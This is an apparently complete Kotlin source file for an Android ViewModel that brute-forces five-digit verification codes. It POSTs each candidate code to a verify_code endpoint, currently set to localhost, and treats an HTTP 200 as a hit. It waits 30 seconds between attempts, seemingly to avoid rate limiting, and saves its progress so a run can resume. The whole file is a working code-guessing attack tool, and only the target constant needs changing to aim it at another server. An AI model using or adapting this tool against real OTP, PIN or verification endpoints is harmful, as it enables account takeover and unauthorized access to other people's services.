package com.vex.bruteforce

import android.app.Application
import android.content.Context
import androidx.lifecycle.AndroidViewModel
import androidx.lifecycle.viewModelScope
import kotlinx.coroutines.*
import kotlinx.coroutines.flow.MutableStateFlow
import kotlinx.coroutines.flow.StateFlow
import okhttp3.*
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.RequestBody.Companion.toRequestBody
import java.io.IOException
import java.util.concurrent.TimeUnit

class BruteForceViewModel(application: Application) : AndroidViewModel(application) {

    private val prefs = application.getSharedPreferences("bruteforce_prefs", Context.MODE_PRIVATE)

    private val _currentCode = MutableStateFlow("---")
    val currentCode: StateFlow<String> = _currentCode

    private val _status = MutableStateFlow("Ожидание")
    val status: StateFlow<String> = _status

    private val _log = MutableStateFlow("Лог:\n")
    val log: StateFlow<String> = _log

    private val _isRunning = MutableStateFlow(false)
    val isRunning: StateFlow<Boolean> = _isRunning

    private var job: Job? = null
    private val client = OkHttpClient.Builder()
        .connectTimeout(10, TimeUnit.SECONDS)
        .readTimeout(10, TimeUnit.SECONDS)
        .build()

    companion object {
        private const val TARGET_URL = "http://localhost:8080/api/verify_code"
        private const val COOLDOWN_SECONDS = 30
        private const val KEY_LAST_CODE = "last_code"
    }

    fun startBruteForce(startCode: Int, endCode: Int) {
        if (_isRunning.value) return

        _isRunning.value = true
        _status.value = "Перебор..."

        job = viewModelScope.launch(Dispatchers.IO) {
            for (code in startCode..endCode) {
                if (!isActive) break

                saveLastCode(code)
                _currentCode.value = String.format("%05d", code)
                _status.value = "Проверка кода..."

                val success = sendVerificationRequest(code)

                if (success) {
                    _status.value = "УСПЕХ! Код: ${String.format("%05d", code)}"
                    appendLog("[УСПЕХ] Найден правильный код: ${String.format("%05d", code)}")
                    break
                } else {
                    appendLog("[НЕВЕРНО] ${String.format("%05d", code)}")
                }

                if (code < endCode) {
                    _status.value = "Ожидание перезарядки ($COOLDOWN_SECONDS сек)..."
                    delay(COOLDOWN_SECONDS * 1000L)
                }
            }

            _isRunning.value = false
            if (_status.value.contains("Перебор") || _status.value.contains("Ожидание")) {
                _status.value = "Завершено"
            }
        }
    }

    fun stopBruteForce() {
        job?.cancel()
        _isRunning.value = false
        _status.value = "Остановлено"
    }

    private suspend fun sendVerificationRequest(code: Int): Boolean = withContext(Dispatchers.IO) {
        val formattedCode = String.format("%05d", code)
        val json = "{\"code\": \"$formattedCode\"}"
        val body = json.toRequestBody("application/json".toMediaType())

        val request = Request.Builder()
            .url(TARGET_URL)
            .post(body)
            .build()

        try {
            val response = client.newCall(request).execute()
            response.use {
                return@use it.isSuccessful && it.code == 200
            }
        } catch (e: IOException) {
            appendLog("[ОШИБКА] Сеть: ${e.message}")
            return@withContext false
        }
    }

    private fun appendLog(message: String) {
        val timestamp = java.text.SimpleDateFormat("HH:mm:ss", java.util.Locale.getDefault()).format(java.util.Date())
        _log.value += "[$timestamp] $message\n"
    }

    private fun saveLastCode(code: Int) {
        prefs.edit().putInt(KEY_LAST_CODE, code).apply()
    }

    fun loadLastCode(): Int {
        return prefs.getInt(KEY_LAST_CODE, 0)
    }

    override fun onCleared() {
        super.onCleared()
        job?.cancel()
    }
}
